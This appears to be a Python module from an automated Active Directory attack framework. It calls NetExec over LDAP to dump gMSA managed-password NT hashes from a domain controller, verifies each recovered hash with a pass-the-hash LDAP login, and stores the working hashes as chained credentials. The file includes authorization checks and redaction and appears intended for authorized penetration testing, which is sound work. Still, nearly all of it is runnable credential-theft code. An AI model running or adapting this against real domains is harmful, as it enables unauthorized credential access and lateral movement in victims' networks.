"""Read an authorized gMSA's managed-password NT hash through NetExec LDAP.

The result is a runtime credential for the named machine account. The public
receipt contains only account names and counts, never the returned hash.
"""
from __future__ import annotations

import re
import tempfile
from dataclasses import replace
from pathlib import Path

from .. import proof, states
from ..recommend import ParamSpec, ParamValue, values
from .base import (CAP_NT_HASH, Capability, ExecutorContext, SecretReveal,
                   StepRecord, ValidationExecutor, redact_argv)


_ACCOUNT = re.compile(
    r"(?im)^.*?\bAccount:\s+(?P<name>[\w.-]+\$)\s+NTLM:\s+"
    r"(?P<value>[0-9a-f]{32}|<no read permissions>)"
)


def parse_gmsa(output: str) -> dict[str, str | None]:
    """Return observed gMSAs, with None where LDAP withheld the password."""
    result = {}
    for match in _ACCOUNT.finditer(output or ""):
        value = match["value"]
        result[match["name"]] = (value.lower() if re.fullmatch(r"[0-9a-f]{32}", value, re.I)
                                  else None)
    return result


def _short_principal(principal: str) -> str:
    return (principal or "").rsplit("\\", 1)[-1].split("@", 1)[0]


def _auth_argv(ctx: ExecutorContext) -> list[str] | None:
    cfg = ctx.config
    caps = ctx.input_caps or {}
    principal = _short_principal(caps.get("principal") or cfg.username or "")
    if not principal:
        return None
    argv = ["-d", cfg.domain, "-u", principal]
    if caps.get("nt_hash"):
        return argv + ["-H", caps["nt_hash"]]
    if caps.get("password"):
        return argv + ["-p", caps["password"]]
    if caps.get("aes_key"):
        return argv + ["--aesKey", caps["aes_key"], "-k"]
    if caps.get("ccache"):
        return argv + ["--use-kcache"]
    if cfg.nt_hash:
        return argv + ["-H", cfg.nt_hash]
    if cfg.password is not None:
        return argv + ["-p", cfg.password]
    if cfg.aes_key:
        return argv + ["--aesKey", cfg.aes_key, "-k"]
    return None


class GMSAReadExecutor(ValidationExecutor):
    recovers_credentials = True
    technique = "GMSA-READ"
    technique_class = "credential_access"
    terminal_kind = "secret_recovered"
    mutating = False
    verified_recipe = True  # an authorized lab DC: <machine-account>$ read <managed-account>$, then LDAP auth succeeded
    pre = frozenset({states.S0_USER_CREDS})
    eff = frozenset({states.S_LOOTED_CREDS, states.S_NT_HASH_CREDS,
                     states.S_GMSA_CREDS})
    recipe_ref = ("nxc ldap <dc> <authorized identity> --gmsa; parse a 32-hex NTLM "
                  "hash for the selected gMSA; authenticate it through a second "
                  "LDAP login; no directory mutation")

    def chain_pre(self, ctx, finding) -> frozenset:
        return self.pre | frozenset({states.S_NT_HASH_CREDS})

    def param_specs(self, ctx: ExecutorContext, finding) -> list[ParamSpec]:
        return [
            ParamSpec(name="dc_host", kind="target_host",
                      description="Domain controller queried for gMSA managed passwords.",
                      recommended=ctx.config.dc_ip,
                      rationale="Use the configured domain controller."),
            ParamSpec(name="gmsa_account", kind="free", required=False,
                      description="Optional gMSA account to recover; blank selects all readable accounts.",
                      recommended=(finding.entity or {}).get("gmsa_account") or "",
                      rationale="Restrict to the selected gMSA when known."),
        ]

    def target_identity(self, ctx, finding, params: dict[str, ParamValue]) -> dict:
        v = values(params)
        target = dict(ctx.config.resolve_target_identity(v["dc_host"]))
        selected = (v["gmsa_account"] or "").strip()
        if not selected:
            observed = ((getattr(ctx, "_last_artifact", None) or {})
                        .get("terminal_fact") or {}).get("accounts") or []
            selected = observed[0] if len(observed) == 1 else ""
        if selected:
            target["principal"] = selected if selected.endswith("$") else selected + "$"
        return target

    def steps_preview(self, ctx, finding, params) -> list[str]:
        return ["nxc ldap <dc_host> <auth> --gmsa (read-only managed-password query)"]

    def read_argv(self, ctx, dc_host: str) -> list[str] | None:
        auth = _auth_argv(ctx)
        return ["nxc", "ldap", dc_host, *auth, "--gmsa"] if auth else None

    def execute(self, ctx: ExecutorContext, finding, params: dict[str, ParamValue]) -> dict:
        v = values(params)
        dc_host, selected = v["dc_host"], (v["gmsa_account"] or "").strip()
        gate = {"classifier": "not_required", "op": None}
        artifact = {
            "steps": [], "gate": gate,
            "mutation": {"applied": False,
                         "rollback": {"performed": False, "method": None, "verified": True}},
            "terminal_fact": None, "complete": False, "errors": [], "_reveal": [],
        }
        verdict = ctx.authorizer.authorize("gmsa_read", {"dc_host": dc_host,
                                                        "account": selected or "*"})
        if verdict == "denied":
            gate.update(classifier="denied", op="gmsa_read")
            artifact["errors"].append("gate_denied:gmsa_read")
            return artifact
        if verdict == "approved":
            gate.update(classifier="approved", op="gmsa_read")
        argv = self.read_argv(ctx, dc_host)
        if argv is None:
            artifact["errors"].append("missing_auth")
            return artifact
        output_dir = Path(ctx.output_dir)
        output_dir.mkdir(parents=True, exist_ok=True)
        verified = set()
        with tempfile.TemporaryDirectory(prefix=".nxc-gmsa-", dir=output_dir) as nxc_path:
            run_env = {**(ctx.env or {}), "NXC_PATH": nxc_path}
            res = ctx.runner.run(argv, env=run_env,
                                 timeout=ctx.config.tool_timeout_s)
            records = parse_gmsa((res.stdout or "") + "\n" + (res.stderr or ""))
            if selected:
                records = {name: value for name, value in records.items()
                           if name.rstrip("$").casefold() == selected.rstrip("$").casefold()}
            clean_run = res.returncode == 0 and not res.error and not res.timed_out
            recovered = {name: value for name, value in records.items() if value} if clean_run else {}
            for name, value in sorted(recovered.items()):
                check = ["nxc", "ldap", dc_host, "-d", ctx.config.domain,
                         "-u", name, "-H", value]
                auth = ctx.runner.run(check, env=run_env,
                                      timeout=ctx.config.tool_timeout_s)
                marker = re.compile(r"\[\+\]\s+(?:[\w.-]+\\)?" + re.escape(name)
                                    + r"(?::|\s|$)", re.I)
                good = (auth.returncode == 0 and not auth.error and not auth.timed_out
                        and bool(marker.search((auth.stdout or "") + "\n"
                                               + (auth.stderr or ""))))
                if good:
                    verified.add(name.casefold())
                artifact["steps"].append(StepRecord(
                    name="gmsa_hash_ldap_login", ok=good,
                    argv_display=redact_argv(check), returncode=auth.returncode,
                    note="recovered gMSA hash authenticated" if good
                         else "recovered gMSA hash not authenticated").as_step())
        artifact["_reveal"] = [SecretReveal(self.technique, "nt_hash",
                                            f"{name}@{ctx.config.domain}", value)
                               for name, value in sorted(recovered.items())]
        artifact["_verified"] = verified
        ok = bool(verified)
        artifact["steps"].insert(0, StepRecord(
            name="gmsa_password_read", ok=bool(recovered), argv_display=redact_argv(argv),
            returncode=res.returncode,
            note=(f"{len(recovered)} account hash(es) recovered" if recovered
                  else "no readable gMSA hash confirmed")).as_step())
        artifact["terminal_fact"] = proof.build_terminal_fact(
            self.terminal_kind, ok=ok,
            predicate=f"read a managed-password NT hash from {dc_host}",
            proof_token=proof.proof_token(self.technique, ctx.config.domain, dc_host,
                                          *sorted(recovered)),
            extra={"account_count": len(recovered), "accounts": sorted(recovered),
                   "verified_count": len(verified)},
        )
        artifact["complete"] = ok
        if not ok:
            artifact["errors"].append(
                "gmsa_hash_not_authenticated" if recovered else "gmsa_hash_not_recovered")
        return artifact

    def revealed_secrets(self, artifact: dict) -> list[SecretReveal]:
        return list(artifact.get("_reveal", []))

    def produced(self, ctx, finding, params, artifact) -> list[Capability]:
        products = super().produced(ctx, finding, params, artifact)
        verified = artifact.get("_verified")
        if verified is None:  # generic typed-recovery contract fixture
            return products
        products = [replace(cap, auth_usable=cap.principal.split("@", 1)[0].casefold()
                            in verified) for cap in products]
        usable = next((cap for cap in products if cap.channel == CAP_NT_HASH
                       and cap.auth_usable), None)
        if usable:
            for state in (states.S_LOOTED_CREDS, states.S_NT_HASH_CREDS,
                          states.S_GMSA_CREDS):
                products.append(Capability(
                    state=state, channel=CAP_NT_HASH, value=usable.value,
                    principal=usable.principal, domain=usable.domain,
                    source_technique=self.technique))
        return products
